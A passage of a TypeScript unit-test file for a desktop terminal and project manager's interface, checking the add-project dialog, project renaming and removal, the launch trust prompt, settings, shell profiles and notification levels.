    // The picker starts at the remembered dir — nothing remembered yet.
    dialogButton(".chappa-dialog-browse")!.click();
    await FLUSH();
    expect(calls.pickDirectory).toEqual([["Choose a project directory", undefined]]);
    expect(field(".chappa-dialog-path").value).toBe("/workspace/code/chappa-ai");
    expect(field(".chappa-dialog-name").value).toBe("chappa-ai");

    // The user renames it, THEN changes the path again: the name must stick.
    type(field(".chappa-dialog-name"), "chappa-ai notes");
    type(field(".chappa-dialog-path"), "/workspace/code/elsewhere");
    expect(field(".chappa-dialog-name").value).toBe("chappa-ai notes");

    dialogButton(".chappa-dialog-ok")!.click();
    await FLUSH();
    // EXACT wire args: the explicit name rides along, never derived.
    expect(calls.addProject).toEqual([["/workspace/code/elsewhere", "chappa-ai notes"]]);
    expect(calls.openProject).toEqual([2]);
    panelDispose(app);
  });

  it("refuses to Add with an empty field and adds nothing on Cancel", async () => {
    const { api, calls } = projectApi();
    const root = document.createElement("div");
    const app = new App({
      root,
      api,
      confirm: async () => false,
      confirmProjectTrust: async () => false,
      canBrowseDirectories: true,
    });
    await app.mount();

    openAddModal(root);
    await FLUSH();
    // Empty path (and therefore empty auto-name): Add is inert, the modal stays.
    expect(dialogButton(".chappa-dialog-ok")!.disabled).toBe(true);
    dialogButton(".chappa-dialog-ok")!.click();
    await FLUSH();
    expect(calls.addProject).toEqual([]);
    expect(document.querySelector(".chappa-dialog-backdrop")).not.toBeNull();

    // A path with the name blanked by hand is still refused.
    type(field(".chappa-dialog-path"), "/p/new");
    type(field(".chappa-dialog-name"), "  ");
    dialogButton(".chappa-dialog-ok")!.click();
    await FLUSH();
    expect(calls.addProject).toEqual([]);

    // Cancel: nothing added, nothing opened.
    dialogButton(".chappa-dialog-cancel")!.click();
    await FLUSH();
    expect(calls.addProject).toEqual([]);
    expect(calls.openProject).toEqual([]);
    expect(document.querySelector(".chappa-dialog-backdrop")).toBeNull();
    panelDispose(app);
  });

  it("offers NO Browse… button when there is no native picker (plain browser)", async () => {
    const { api, calls } = projectApi();
    const root = document.createElement("div");
    // jsdom is not Tauri, so the default `canBrowseDirectories` is false.
    const app = new App({ root, api, confirm: async () => false, confirmProjectTrust: async () => false });
    await app.mount();
    openAddModal(root);
    await FLUSH();
    expect(dialogButton(".chappa-dialog-browse")).toBeNull();

    // The typed-path field is the whole fallback and still works. The name
    // was never edited, so the wire carries null — Rust owns the default
    // (yml name → folder basename), never the preview text.
    type(field(".chappa-dialog-path"), "/p/typed");
    dialogButton(".chappa-dialog-ok")!.click();
    await FLUSH();
    expect(calls.addProject).toEqual([["/p/typed", null]]);
    expect(calls.pickDirectory).toEqual([]);
    panelDispose(app);
  });

  it("remembers the browsed directory across adds (localStorage round trip)", async () => {
    const { api, calls } = projectApi({ picked: "/workspace/work/chappa-ai" });
    const root = document.createElement("div");
    const app = new App({
      root,
      api,
      confirm: async () => false,
      confirmProjectTrust: async () => false,
      canBrowseDirectories: true,
    });
    await app.mount();

    openAddModal(root);
    await FLUSH();
    dialogButton(".chappa-dialog-browse")!.click();
    await FLUSH();
    dialogButton(".chappa-dialog-ok")!.click();
    await FLUSH();
    // Browsed, never renamed → untouched name rides as null.
    expect(calls.addProject).toEqual([["/workspace/work/chappa-ai", null]]);
    // The PARENT is remembered: the next add starts among the siblings, not
    // inside the project just added.
    expect(window.localStorage.getItem(LAST_DIR_KEY)).toBe("/workspace/work");

    // Second add: the picker is asked to start there.
    openAddModal(root);
    await FLUSH();
    dialogButton(".chappa-dialog-browse")!.click();
    await FLUSH();
    expect(calls.pickDirectory[1]).toEqual(["Choose a project directory", "/workspace/work"]);
    dialogButton(".chappa-dialog-cancel")!.click();
    await FLUSH();
    panelDispose(app);
  });

  it("remembers a drive-ABSOLUTE parent for a drive-root project (C:\\chappa-ai → C:\\)", async () => {
    // The old parent derivation stored the bare "C:" — a drive-RELATIVE
    // string that resolves against the drive's per-process CWD, so the next
    // picker opened somewhere arbitrary.
    const { api } = projectApi({ picked: "C:\\chappa-ai" });
    const root = document.createElement("div");
    const app = new App({
      root,
      api,
      confirm: async () => false,
      confirmProjectTrust: async () => false,
      canBrowseDirectories: true,
    });
    await app.mount();
    openAddModal(root);
    await FLUSH();
    dialogButton(".chappa-dialog-browse")!.click();
    await FLUSH();
    dialogButton(".chappa-dialog-ok")!.click();
    await FLUSH();
    expect(window.localStorage.getItem(LAST_DIR_KEY)).toBe("C:\\");
    panelDispose(app);
  });

  it("stores NO breadcrumb for a parentless (relative) path", async () => {
    // The old code stored the path ITSELF here — a relative breadcrumb the
    // picker cannot use.
    const { api, calls } = projectApi();
    const root = document.createElement("div");
    const app = new App({
      root,
      api,
      confirm: async () => false,
      confirmProjectTrust: async () => false,
      promptAddProject: async () => ({ path: "relative", name: "rel" }),
    });
    await app.mount();
    openAddModal(root);
    await FLUSH();
    expect(calls.addProject).toEqual([["relative", "rel"]]);
    expect(window.localStorage.getItem(LAST_DIR_KEY)).toBeNull();
    panelDispose(app);
  });

  it("the switcher's ✎ opens the Edit-project pane, whose name field renames", async () => {
    const { api, calls } = projectApi();
    const root = document.createElement("div");
    const app = new App({
      root,
      api,
      confirm: async () => false,
      confirmProjectTrust: async () => false,
    });
    await app.mount();
    await app.openProject(1);
    await FLUSH();
    expect(root.querySelector(".chappa-project-switcher")?.textContent).toBe("chappa-ai");

    click(root.querySelector<HTMLButtonElement>(".chappa-project-switcher")!);
    const pencil = root.querySelector<HTMLButtonElement>(".chappa-project-rename")!;
    expect(pencil.title).toBe('Edit "chappa-ai"…');
    click(pencil);
    // The pane opens on this project; the ✎ never doubles as "open this
    // project" (the menu closes, nothing else opens).
    expect(app.editPaneElement!.style.display).toBe("flex");
    const nameField = app.editPaneElement!.querySelector<HTMLInputElement>('[data-field="name"]')!;
    expect(nameField.value).toBe("chappa-ai");
    nameField.value = "chappa-ai notes";
    nameField.dispatchEvent(new Event("change"));
    await FLUSH();
    await FLUSH();

    // EXACT wire args.
    expect(calls.renameProject).toEqual([[1, "chappa-ai notes"]]);
    expect(calls.openProject).toEqual([1]);
    // Local state follows: the switcher, the SECTION HEADER (it kept the old
    // name until an unrelated status event before the review fix),
    // and the menu row.
    expect(root.querySelector(".chappa-project-switcher")?.textContent).toBe("chappa-ai notes");
    expect(root.querySelector(".chappa-project-name")?.textContent).toBe("chappa-ai notes");
    click(root.querySelector<HTMLButtonElement>(".chappa-project-switcher")!);
    expect(root.querySelector(".chappa-project-option-name")?.textContent).toBe("chappa-ai notes");
    panelDispose(app);
  });

  it("removes a project from the switcher's 🗑 after a confirm, listing what stops", async () => {
    const confirms: Array<[string, string[]]> = [];
    const { api, calls } = projectApi();
    const root = document.createElement("div");
    const app = new App({
      root,
      api,
      confirm: async () => false,
      confirmProjectTrust: async () => false,
      confirmProjectRemove: async (name, running) => {
        confirms.push([name, running]);
        return true;
      },
    });
    await app.mount();
    await app.openProject(1);
    await FLUSH();
    // A running process must be named in the confirm.
    const row = [...(app as unknown as { openProjects: Map<number, { processRows: Map<string, { status: string }> }> }).openProjects.get(1)!.processRows.values()][0];
    row.status = "running";

    click(root.querySelector<HTMLButtonElement>(".chappa-project-switcher")!);
    const trash = root.querySelector<HTMLButtonElement>(".chappa-project-remove")!;
    expect(trash.title).toBe('Remove "chappa-ai" from chappa-ai (files stay on disk)');
    click(trash);
    await FLUSH();

    expect(confirms).toEqual([["chappa-ai", ["import + summarize on open"]]]);
    expect(calls.removeProject).toEqual([1]);
    // The 🗑 never doubles as "open this project"; the row is gone and the
    // project view closed.
    expect(calls.openProject).toEqual([1]);
    click(root.querySelector<HTMLButtonElement>(".chappa-project-switcher")!);
    expect(root.querySelector(".chappa-project-option")).toBeNull();
    // The expanded section is hidden (its name span is a persistent element)
    // and the switcher is back to its placeholder.
    expect(root.querySelector<HTMLElement>(".chappa-project-section")?.style.display).toBe("none");
    expect(root.querySelector(".chappa-project-switcher")?.textContent).toBe("Project…");
    panelDispose(app);
  });

  it("a declined or failed remove leaves the project alone", async () => {
    const { api, calls } = projectApi();
    const root = document.createElement("div");
    let answer = false;
    const shown: string[] = [];
    const app = new App({
      root,
      api,
      confirm: async () => false,
      confirmProjectTrust: async () => false,
      confirmProjectRemove: async () => answer,
      showError: async (m) => {
        shown.push(m);
      },
    });
    await app.mount();
    click(root.querySelector<HTMLButtonElement>(".chappa-project-switcher")!);
    click(root.querySelector<HTMLButtonElement>(".chappa-project-remove")!);
    await FLUSH();
    expect(calls.removeProject).toEqual([]);

    // Confirmed but Rust refuses: the error surfaces, the row survives.
    answer = true;
    api.removeProject = vi.fn(async () => {
      throw new Error("no such project: 1");
    });
    click(root.querySelector<HTMLButtonElement>(".chappa-project-switcher")!);
    click(root.querySelector<HTMLButtonElement>(".chappa-project-remove")!);
    await FLUSH();
    expect(shown.length).toBe(1);
    expect(shown[0]).toContain("no such project");
    click(root.querySelector<HTMLButtonElement>(".chappa-project-switcher")!);
    expect(root.querySelector(".chappa-project-option-name")?.textContent).toBe("chappa-ai");
    panelDispose(app);
  });

  it("a blank or unchanged rename never reaches the wire", async () => {
    const answers = ["   ", "chappa-ai", ""];
    for (const answer of answers) {
      const { api, calls } = projectApi();
      const root = document.createElement("div");
      const app = new App({
        root,
        api,
        confirm: async () => false,
        confirmProjectTrust: async () => false,
      });
      await app.mount();
      // The ✎ reaches a CLOSED project too: the pane no longer needs the
      // project open.
      click(root.querySelector<HTMLButtonElement>(".chappa-project-switcher")!);
      click(root.querySelector<HTMLButtonElement>(".chappa-project-rename")!);
      const nameField = app.editPaneElement!.querySelector<HTMLInputElement>('[data-field="name"]')!;
      nameField.value = answer;
      nameField.dispatchEvent(new Event("change"));
      await FLUSH();
      expect(calls.renameProject, JSON.stringify(answer)).toEqual([]);
      expect(nameField.value).toBe("chappa-ai"); // reverted, not stored blank
      panelDispose(app);
    }
  });

  it("the badge bar lists every stored project, rings the expanded one, and opens a closed one on click", async () => {
    const { api, calls } = projectApi();
    const root = document.createElement("div");
    const app = new App({
      root,
      api,
      confirm: async () => false,
      confirmProjectTrust: async () => false,
    });
    await app.mount();
    const items = () => [...root.querySelectorAll<HTMLButtonElement>(".chappa-badge-bar-item")];
    // The tiles sit atop the project sidebar's projects part and list the
    // stored project, dimmed (not open) and unringed.
    expect(
      root.querySelector(".chappa-rail-projects-part")?.firstElementChild?.classList.contains("chappa-badge-bar"),
    ).toBe(true);
    expect(items().map((i) => i.dataset.id)).toEqual(["1"]);
    expect(items()[0].querySelector(".chappa-project-badge")?.textContent).toBe("CA");
    expect(items()[0].classList.contains("open")).toBe(false);
    expect(items()[0].classList.contains("expanded")).toBe(false);
    expect(root.querySelector(".chappa-badge-bar-add")).not.toBeNull();
    // A click opens it; the repaint rings it.
    click(items()[0]);
    await FLUSH();
    await FLUSH();
    expect(calls.openProject).toEqual([1]);
    expect(items()[0].classList.contains("open")).toBe(true);
    expect(items()[0].classList.contains("expanded")).toBe(true);
    expect(items()[0].getAttribute("aria-pressed")).toBe("true");
    panelDispose(app);
  });

  /** An open answer whose chappa.yml awaits trust, with one auto-start command. */
  const untrustedOpen = (): ipc.OpenProjectResult => ({
    project: { id: 1, name: "chappa-ai", path: "/p/chappa-ai", icon: null, notificationLevel: null },
    trustPending: true,
    trustPrompt: promptOf(["py app/summarize.py"]),
    trustHash: "h",
    processes: [
      { name: "s", command: "py app/summarize.py", status: "stopped", autoStart: true, autoRestart: false, restartWhenChanged: [], termId: null, exitCode: null, notificationLevel: null, workingDir: null, env: {}, favorite: false, disableAutoRename: false },
    ],
  });

  /** Start an app whose last run had project 1 expanded, under `atLaunch`. */
  async function launchWith(atLaunch: Settings["atLaunch"]) {
    writeNavProject(1);
    const { api, calls } = projectApi({ openResult: untrustedOpen() });
    const asked: string[][] = [];
    const root = document.createElement("div");
    const app = new App({
      root,
      api,
      settings: stubSettings({ atLaunch }).store,
      confirm: async () => false,
      confirmProjectTrust: async (commands) => {
        asked.push(shellLines(commands));
        return true;
      },
    });
    await app.mount();
    await FLUSH();
    await FLUSH();
    const tile = (): HTMLButtonElement => root.querySelector<HTMLButtonElement>(".chappa-badge-bar-item")!;
    return { app, root, calls, asked, tile };
  }

  it("At launch, Nothing (the default): the last project is neither opened nor selected", async () => {
    const { app, calls, asked, tile } = await launchWith("nothing");
    expect(calls.openProject).toEqual([]);
    expect(asked).toEqual([]);
    expect(tile().classList.contains("expanded")).toBe(false);
    expect(tile().classList.contains("open")).toBe(false);
    panelDispose(app);
  });

  it("At launch, Select the last project: its tile and sections show, nothing starts and no trust question until it is clicked", async () => {
    const { app, root, calls, asked, tile } = await launchWith("select-last");
    expect(calls.openProject).toEqual([1]);
    expect(tile().classList.contains("expanded")).toBe(true);
    expect(tile().classList.contains("deferred")).toBe(true);
    expect(tile().title).toBe("chappa-ai (not started: click to open)");
    expect(root.querySelector(".chappa-project-name")?.textContent).toBe("chappa-ai");
    expect(asked).toEqual([]);
    expect(calls.confirmTrust).toEqual([]);
    expect(calls.startProcess).toEqual([]);
    // Clicking the tile is the launch: the trust question, then auto-start.
    tile().click();
    await FLUSH();
    await FLUSH();
    expect(asked).toEqual([["py app/summarize.py"]]);
    expect(calls.confirmTrust).toEqual([[1, true]]);
    expect(calls.openProject).toEqual([1]);
    expect(tile().classList.contains("deferred")).toBe(false);
    expect(tile().classList.contains("expanded")).toBe(true);
    panelDispose(app);
  });

  it("At launch, Re-open the last project: it opens as a tile click would, trust question included", async () => {
    const { app, calls, asked, tile } = await launchWith("reopen-last");
    expect(calls.openProject).toEqual([1]);
    expect(asked).toEqual([["py app/summarize.py"]]);
    expect(calls.confirmTrust).toEqual([[1, true]]);
    expect(tile().classList.contains("expanded")).toBe(true);
    expect(tile().classList.contains("deferred")).toBe(false);
    // Collapsing forgets the project for the next start.
    tile().click();
    expect(readNavProject()).toBeNull();
    panelDispose(app);
  });

  it("the expanded project is remembered for the next start whatever At launch says", async () => {
    const { api } = projectApi();
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => false, confirmProjectTrust: async () => false });
    await app.mount();
    expect(readNavProject()).toBeNull();
    root.querySelector<HTMLButtonElement>(".chappa-badge-bar-item")!.click();
    await FLUSH();
    await FLUSH();
    expect(readNavProject()).toBe(1);
    panelDispose(app);
  });

  it("a remembered project that is not stored any more is forgotten quietly; the remembered tab still comes back", async () => {
    writeNavProject(42);
    writeNavTab("prs");
    const { api, calls } = projectApi();
    const root = document.createElement("div");
    const app = new App({ root, api, settings: stubSettings({ atLaunch: "reopen-last" }).store, confirm: async () => false, confirmProjectTrust: async () => false });
    await app.mount();
    await FLUSH();
    expect(calls.openProject).toEqual([]);
    // PRs is not switched off, so its tab comes back even with no source.
    expect(root.querySelector('.chappa-nav-tab[data-tab="prs"]')?.classList.contains("selected")).toBe(true);
    panelDispose(app);
  });

  it("clicking the expanded project's badge again collapses it to the workspace overview", async () => {
    const { api } = projectApi();
    const root = document.createElement("div");
    const app = new App({
      root,
      api,
      confirm: async () => false,
      confirmProjectTrust: async () => false,
    });
    await app.mount();
    const items = () => [...root.querySelectorAll<HTMLButtonElement>(".chappa-badge-bar-item")];
    const summaries = () => root.querySelectorAll(".chappa-project-summary").length;
    click(items()[0]);
    await FLUSH();
    await FLUSH();
    expect(items()[0].classList.contains("expanded")).toBe(true);
    expect(summaries()).toBe(0);
    // The ringed badge is a pressed toggle: a second click collapses the
    // project. It stays open (undimmed) and is listed as a summary row.
    click(items()[0]);
    await FLUSH();
    expect(items()[0].classList.contains("expanded")).toBe(false);
    expect(items()[0].getAttribute("aria-pressed")).toBe("false");
    expect(items()[0].classList.contains("open")).toBe(true);
    expect(summaries()).toBe(1);
    // A third click expands it again; the summary row goes.
    click(items()[0]);
    await FLUSH();
    expect(items()[0].classList.contains("expanded")).toBe(true);
    expect(summaries()).toBe(0);
    panelDispose(app);
  });
});

// --- settings: gear, pane, new-terminal profiles -------------------

describe("App settings", () => {
  it("puts a gear + Settings entry at the BOTTOM of the activity bar", async () => {
    const { api } = stubApi();
    const settings = stubSettings();
    const root = document.createElement("div");
    const app = new App({ root, api, settings: settings.store, confirm: async () => false });
    await app.mount();

    const bar = root.querySelector(".chappa-activity-bar")!;
    const gear = bar.querySelector<HTMLButtonElement>(".chappa-rail-gear")!;
    expect(gear.textContent).toContain("Settings");
    // The footer is the bar's LAST child, after the tabs (its auto top margin
    // pins it to the bottom).
    expect(bar.lastElementChild?.classList.contains("chappa-rail-footer")).toBe(true);
    expect(root.querySelector(".chappa-rail .chappa-rail-gear")).toBeNull();
    panelDispose(app);
  });

  it("the gear toggles the settings overlay open and closed", async () => {
    const { api } = stubApi();
    const settings = stubSettings();
    const root = document.createElement("div");
    const app = new App({ root, api, settings: settings.store, confirm: async () => false });
    await app.mount();

    const gear = root.querySelector<HTMLButtonElement>(".chappa-rail-gear")!;
    expect(app.settingsPaneElement).toBeNull();
    gear.click();
    expect(app.settingsPaneElement!.style.display).toBe("flex");
    // Fresh defaults: the marks toggle renders OFF (deliberate opt-in).
    const marks = app.settingsPaneElement!.querySelector<HTMLInputElement>(
      '[data-setting="syntheticPromptMarks"]',
    )!;
    expect(marks.checked).toBe(false);
    gear.click();
    expect(app.settingsPaneElement!.style.display).toBe("none");
    panelDispose(app);
  });

  it("loads settings BEFORE the first spawn", async () => {
    const { api } = stubApi();
    const settings = stubSettings({ fontSize: 16 });
    const root = document.createElement("div");
    const app = new App({ root, api, settings: settings.store, confirm: async () => false });
    await app.mount();
    await app.newShell(); // blank start: the first spawn must follow settings load
    expect(settings.api.getSettings).toHaveBeenCalledTimes(1);
    expect(settings.api.getSettings.mock.invocationCallOrder[0]).toBeLessThan(
      (api.createTerminal as ReturnType<typeof vi.fn>).mock.invocationCallOrder[0],
    );
    panelDispose(app);
  });

  it("a font change re-measures every open panel", async () => {
    const { api } = stubApi();
    const settings = stubSettings();
    const root = document.createElement("div");
    const app = new App({ root, api, settings: settings.store, confirm: async () => false });
    await app.mount();
    await app.newShell();
    await FLUSH();

    const panels = [
      ...(app as unknown as { entries: Map<number, RailEntry> }).entries.values(),
    ].map((e) => e.panel);
    const spies = panels.map((p) => vi.spyOn(p, "setFontMetrics"));
    await settings.store.update({ fontSize: 16 });
    await FLUSH();
    for (const spy of spies) expect(spy).toHaveBeenCalledWith("Geist Mono", 16, 1.2);

    // A change that touches nothing font-related re-measures nothing.
    for (const spy of spies) spy.mockClear();
    await settings.store.update({ copyOnSelect: true });
    await FLUSH();
    for (const spy of spies) expect(spy).not.toHaveBeenCalled();
    panelDispose(app);
  });
});

describe("App new-terminal menu", () => {
  const profiles = [
    { name: "Windows PowerShell", command: "powershell.exe -NoLogo", enabled: true },
    { name: "Git Bash", command: "bash.exe", enabled: false },
  ];

  async function mounted(seed = { shellProfiles: profiles }) {
    const { api, ids } = stubApi();
    const settings = stubSettings(seed);
    const root = document.createElement("div");
    const app = new App({ root, api, settings: settings.store, confirm: async () => false });
    await app.mount();
    return { api, ids, root, app };
  }

  it("offers only ENABLED profiles (plus the default shell)", async () => {
    const { root, app } = await mounted();
    root.querySelector<HTMLButtonElement>(".chappa-new-term-menu")!;
    const buttons = root.querySelectorAll<HTMLButtonElement>(".chappa-new-term");
    buttons[1].click(); // the ▾ affordance
    const options = [...root.querySelectorAll<HTMLButtonElement>(".chappa-new-term-option")];
    expect(options.map((o) => o.textContent)).toEqual(["Default shell", "Windows PowerShell"]);
    // The disabled profile is absent — that is exactly what the toggle means.
    expect(options.some((o) => o.dataset.profile === "Git Bash")).toBe(false);
    panelDispose(app);
  });

  it("choosing a profile spawns with `profile` in the spec", async () => {
    const { api, root, app } = await mounted();
    root.querySelectorAll<HTMLButtonElement>(".chappa-new-term")[1].click();
    root.querySelectorAll<HTMLButtonElement>(".chappa-new-term-option")[1].click();
    await FLUSH();
    const calls = (api.createTerminal as ReturnType<typeof vi.fn>).mock.calls;
    expect(calls[calls.length - 1][0].spec.profile).toBe("Windows PowerShell");
    // `command` stays empty: the profile is resolved Rust-side.
    expect(calls[calls.length - 1][0].spec.command).toBe("");
    panelDispose(app);
  });

  it("the plain ＋ keeps today's behaviour: default shell, no profile", async () => {
    const { api, root, app } = await mounted();
    root.querySelectorAll<HTMLButtonElement>(".chappa-new-term")[0].click();
    await FLUSH();
    const calls = (api.createTerminal as ReturnType<typeof vi.fn>).mock.calls;
    expect(calls[calls.length - 1][0].spec.profile).toBeUndefined();
    expect(calls[calls.length - 1][0].spec.command).toBe("");
    panelDispose(app);
  });

  it("says so when there is nothing enabled to offer", async () => {
    const { root, app } = await mounted({ shellProfiles: [] });
    root.querySelectorAll<HTMLButtonElement>(".chappa-new-term")[1].click();
    expect(root.querySelector(".chappa-new-term-empty")?.textContent).toBe(
      "No enabled shell profiles",
    );
    panelDispose(app);
  });
});

// --- notification levels -------------------------------------------

/** The event handlers the Tauri wiring calls, reached the established way:
 *  a cast through `unknown` (the applyProcessStatus pattern above). */
type NotifyDriver = {
  applyBell: (p: ipc.TerminalEventDto) => void;
  applyNotify: (p: ipc.TerminalEventDto) => void;
  applyActivity: (p: ipc.TerminalEventDto) => void;
  windowFocused: boolean;
  activeId: number | null;
};

const drive = (app: App): NotifyDriver => app as unknown as NotifyDriver;

const bellEvent = (id: number): ipc.TerminalEventDto => ({
  event: "term://bell",
  term_id: id,
  seq: 0,
});

/** The open project command row whose pane is terminal `termId`. */
function processRowByTerm(app: App, termId: number): ProcessRow {
  const open = (app as unknown as { openProjects: Map<number, { processRows: Map<string, ProcessRow> }> })
    .openProjects;
  for (const state of open.values()) {
    for (const row of state.processRows.values()) if (row.termId === termId) return row;
  }
  throw new Error(`no command row for term ${termId}`);
}

const notifyEvent = (id: number, title: string, body: string): ipc.TerminalEventDto => ({
  event: "term://notify",
  term_id: id,
  seq: 0,
  title,
  body,
});

function contextMenu(el: Element): void {
  el.dispatchEvent(new MouseEvent("contextmenu", { bubbles: true, cancelable: true }));
}

function submenuItems(root: HTMLElement): HTMLButtonElement[] {
  return [...root.querySelectorAll<HTMLButtonElement>(".chappa-row-submenu .chappa-row-menu-item")];
}

function levelOptions(app: App): HTMLButtonElement[] {
  // The project-default picker relocated into the Edit-project pane (task
  // 44); it is queried through `app.editPaneElement`, not the root.
  const pane = app.editPaneElement;
  if (!pane) return [];
  return [
    ...pane.querySelectorAll<HTMLButtonElement>(
      '[data-setting="notificationLevel"] .chappa-segmented-option',
    ),
  ];
}

/** A hand-moved clock for tests that send several bells or notifications to
 *  one terminal: events closer than the merge window are one event. */
function testClock(): { now: () => number; advance: (ms: number) => void } {
  let t = Date.now();
  return {
    now: () => t,
    advance: (ms) => {
      t += ms;
    },
  };
}

async function openedProject(over?: Parameters<typeof projectApi>[0], now?: () => number) {
  const { api, calls } = projectApi(over);
  const root = document.createElement("div");
  document.body.appendChild(root);
  const app = new App({
    root,
    api,
    confirm: async () => false,
    confirmProjectTrust: async () => false,
    ...(now ? { now } : {}),
  });
  await app.mount();
  await app.newShell(); // blank start: spawn the mount shell explicitly
  await app.openProject(1);
  await FLUSH();
  return { api, calls, root, app };
}

describe("App notification levels — the project picker in the Edit pane", () => {
  it("puts a segmented All | Important | None picker in the Edit-project pane", async () => {
    const { root, app } = await openedProject();
    app.openEditPane(1);
    const picker = app.editPaneElement!.querySelector<HTMLElement>('[data-setting="notificationLevel"]')!;
    expect(picker).not.toBeNull();
    // It now lives in the Edit-project pane, NOT the rail.
    expect(picker.closest(".chappa-edit-pane")).not.toBeNull();
    const opts = levelOptions(app);
    expect(opts.map((o) => o.textContent)).toEqual(["All", "Important", "None"]);
    // A null project default resolves to 'all' — the underlined option.
    expect(opts[0].getAttribute("aria-checked")).toBe("true");
    panelDispose(app);
    root.remove();
  });

  it("persists a picked project default with the exact wire args", async () => {
    const { calls, root, app } = await openedProject();
    app.openEditPane(1);
    const opts = levelOptions(app);
    opts[1].click();
    await FLUSH();
    // processName null = the PROJECT default.
    expect(calls.setLevel).toEqual([[1, null, "important"]]);
    expect(opts[1].getAttribute("aria-checked")).toBe("true");
    panelDispose(app);
    root.remove();
  });

  it("picking All CLEARS the project default (null on the wire, not 'all')", async () => {
    // 'all' is the bottom of the resolution chain, so explicit-all ≡ unset —
    // clearing keeps a never-customized projects.json entry byte-identical
    //. Process OVERRIDES are exempt: an explicit per-process
    // "all" beats a project default of "none" and persists verbatim.
    const { calls, root, app } = await openedProject({
      projects: [{ id: 1, name: "chappa-ai", path: "/p/chappa-ai", icon: null, notificationLevel: "none" }],
    });
    app.openEditPane(1);
    const opts = levelOptions(app);
    opts[0].click();
    await FLUSH();
    expect(calls.setLevel).toEqual([[1, null, null]]);
    expect(opts[0].getAttribute("aria-checked")).toBe("true");
    panelDispose(app);
    root.remove();
  });

  it("reverts the optimistic picker value when the persist fails", async () => {
    // A silently swallowed write failure left the UI filtering with a level
    // that never landed on disk — the local value must snap
    // back and the picker re-render.
    const { root, app } = await openedProject();
    app.openEditPane(1);
    (app as unknown as { api: { setNotificationLevel: () => Promise<void> } }).api.setNotificationLevel =
      async () => {
        throw new Error("disk full");
      };
    levelOptions(app)[2].click();
    await FLUSH();
    // The revert re-syncs the pane — re-query. Back to the resolved 'all'.
    const opts = levelOptions(app);
    expect(opts[0].getAttribute("aria-checked")).toBe("true");
    expect(opts[2].getAttribute("aria-checked")).toBe("false");
    panelDispose(app);
    root.remove();
  });

  it("suppresses the webview's native context menu except on text fields", async () => {
    // A desktop app never shows Back/Refresh/Print/Inspect (host
    // round: right-clicking a rail row surfaced the browser menu).
    const { root, app } = await openedProject();
    const onRail = new MouseEvent("contextmenu", { bubbles: true, cancelable: true });
    root.dispatchEvent(onRail);
    expect(onRail.defaultPrevented).toBe(true);
    // Editable fields keep the native menu (right-click copy/paste).
    const input = document.createElement("input");
    document.body.appendChild(input);
    const onInput = new MouseEvent("contextmenu", { bubbles: true, cancelable: true });
    input.dispatchEvent(onInput);
    expect(onInput.defaultPrevented).toBe(false);
    input.remove();
    panelDispose(app);
    root.remove();
  });

  it("shows a stored project default as the active option on open", async () => {
    const { root, app } = await openedProject({
      projects: [{ id: 1, name: "chappa-ai", path: "/p/chappa-ai", icon: null, notificationLevel: "none" }],
    });
    app.openEditPane(1);
    const opts = levelOptions(app);
    expect(opts[2].getAttribute("aria-checked")).toBe("true");
    expect(opts[0].getAttribute("aria-checked")).toBe("false");
    panelDispose(app);
    root.remove();
  });
});

describe("App notification levels — the command context menu", () => {
  it("right-clicks open the menu without disturbing click-to-activate", async () => {
    const { calls, root, app } = await openedProject();
    const rows = projectRows(root);
    const menu = root.querySelector<HTMLElement>(".chappa-row-menu")!;
    expect(menu.style.display).toBe("none");

    // The never-started command offers Start…
    contextMenu(rows[1]);
    expect(menu.style.display).toBe("block");
    const primary = menu.querySelector<HTMLButtonElement>(".chappa-row-menu-item")!;
    expect(primary.textContent).toBe("Start");
    expect(primary.dataset.action).toBe("start");

    // …and the auto-started one offers Stop (only the applicable item shows).
    contextMenu(rows[0]);
    expect(primary.textContent).toBe("Stop");
    expect(primary.dataset.action).toBe("stop");

    // A press OUTSIDE dismisses (capture-phase, inside-guarded).
    document.body.dispatchEvent(new MouseEvent("mousedown", { bubbles: true }));
    expect(menu.style.display).toBe("none");

    // The pinned left-click behaviour is untouched: the card still activates.
    click(rows[1]);
    expect(rows[1].classList.contains("active")).toBe(true);
    expect(menu.style.display).toBe("none");

    // Start from the menu runs the row's existing action.
    contextMenu(rows[1]);
    primary.click();
    await FLUSH();
    expect(calls.startProcess.map((c) => c[1])).toContain("chappa-ai tui");
    panelDispose(app);
    root.remove();
  });

  it("Copy command writes the command line to the clipboard", async () => {
    const writeText = vi.fn(async () => {});
    Object.defineProperty(navigator, "clipboard", {
      value: { writeText },
      configurable: true,
    });
    const { root, app } = await openedProject();
    contextMenu(projectRows(root)[0]);
    const copy = [
      ...root.querySelectorAll<HTMLButtonElement>(".chappa-row-menu > .chappa-row-menu-item"),
    ].find((b) => b.textContent === "Copy command")!;
    copy.click();
    await FLUSH();
    expect(writeText).toHaveBeenCalledWith("py app/summarize.py");
    panelDispose(app);
    root.remove();
  });

  it("the submenu reflects the resolved level — inherited, then override", async () => {
    const { calls, root, app } = await openedProject();
    const rows = projectRows(root);
    contextMenu(rows[0]);
    const toggle = root.querySelector<HTMLButtonElement>(".chappa-row-submenu-toggle")!;
    expect(toggle.textContent).toBe("Notification level ▸");
    const sub = root.querySelector<HTMLElement>(".chappa-row-submenu")!;
    expect(sub.classList.contains("open")).toBe(false);
    toggle.click();
    expect(sub.classList.contains("open")).toBe(true);

    let items = submenuItems(root);
    expect(items.map((i) => i.dataset.level)).toEqual(["inherit", "all", "important", "none"]);
    // No override, no project default: Inherit is checked and NAMES what is
    // inherited ('all' is the bottom of the resolution chain).
    expect(items[0].textContent).toContain("Inherit (All)");
    expect(items[0].dataset.checked).toBe("true");
    expect(items.filter((i) => i.dataset.checked).length).toBe(1);

    // Pick None: the OVERRIDE persists with the process name.
    items[3].click();
    expect(calls.setLevel).toEqual([[1, "import + summarize on open", "none"]]);
    expect((root.querySelector(".chappa-row-menu") as HTMLElement).style.display).toBe("none");

    // Reopen: the checkmark moved to the override, off Inherit.
    contextMenu(rows[0]);
    toggle.click();
    items = submenuItems(root);
    expect(items[0].dataset.checked).toBeUndefined();
    expect(items[3].dataset.checked).toBe("true");
    expect(items.filter((i) => i.dataset.checked).length).toBe(1);

    // Inherit CLEARS the override: level null on the wire.
    items[0].click();
    expect(calls.setLevel[1]).toEqual([1, "import + summarize on open", null]);

    // Back to inherited, and the Inherit row is checked again.
    contextMenu(rows[0]);
    toggle.click();
    expect(submenuItems(root)[0].dataset.checked).toBe("true");
    panelDispose(app);
    root.remove();
  });

  it("the Inherit label follows the project default", async () => {
    const { root, app } = await openedProject();
    app.openEditPane(1);
